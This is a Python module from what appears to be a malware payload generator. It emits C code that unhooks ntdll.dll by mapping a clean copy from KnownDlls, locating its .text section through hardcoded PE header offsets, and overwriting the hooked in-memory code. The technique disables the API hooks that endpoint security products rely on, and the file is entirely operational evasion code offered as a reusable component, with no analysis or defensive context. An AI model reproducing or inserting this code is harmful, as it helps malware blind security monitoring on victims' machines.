class _unhook_ntdll:
    def __init__(self):
        self.name = "unhook-ntdll"
        self.desc = "Unhook ntdll by remapping from KnownDlls"

    def gen_header(self):
        return "int _unhook_ntdll(void);"

    def gen_helpers(self):
        return ""

    def gen_code(self, hash_target=None):
        return """
int _unhook_ntdll(void) {
    HANDLE hKnown = CreateFileA("\\\\.\\\\KnownDlls\\\\ntdll.dll", GENERIC_READ, FILE_SHARE_READ, 0, OPEN_EXISTING, 0, 0);
    if (hKnown == INVALID_HANDLE_VALUE) return 0;

    HANDLE hMap = CreateFileMappingA(hKnown, 0, PAGE_READONLY, 0, 0, 0);
    CloseHandle(hKnown);
    if (!hMap) return 0;

    void* pClean = MapViewOfFile(hMap, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(hMap);
    if (!pClean) return 0;

    void* pNtdll = GetModuleHandleA("ntdll.dll");
    if (!pNtdll) {
        UnmapViewOfFile(pClean);
        return 0;
    }

    unsigned char* base = (unsigned char*)pNtdll;
    unsigned int exp_rva = *(unsigned int*)(base + 0x3C);
    unsigned char* nt_hdr = base + exp_rva;
    unsigned int text_rva = 0;
    unsigned int text_size = 0;

    for (int i = 0; i < 20; i++) {
        char* name = (char*)(nt_hdr + 0xF8 + (i * 0x28));
        if (*(unsigned int*)name == 0x7865742E) {
            text_rva = *(unsigned int*)(nt_hdr + 0xF8 + (i * 0x28) + 0x0C);
            text_size = *(unsigned int*)(nt_hdr + 0xF8 + (i * 0x28) + 0x08);
            break;
        }
    }

    if (!text_rva || !text_size) {
        UnmapViewOfFile(pClean);
        return 0;
    }

    DWORD old;
    unsigned char* dst = base + text_rva;
    unsigned char* src = (unsigned char*)pClean + text_rva;

    VirtualProtect(dst, text_size, PAGE_EXECUTE_READWRITE, &old);
    memcpy(dst, src, text_size);
    VirtualProtect(dst, text_size, old, &old);

    UnmapViewOfFile(pClean);
    return 1;
}
"""
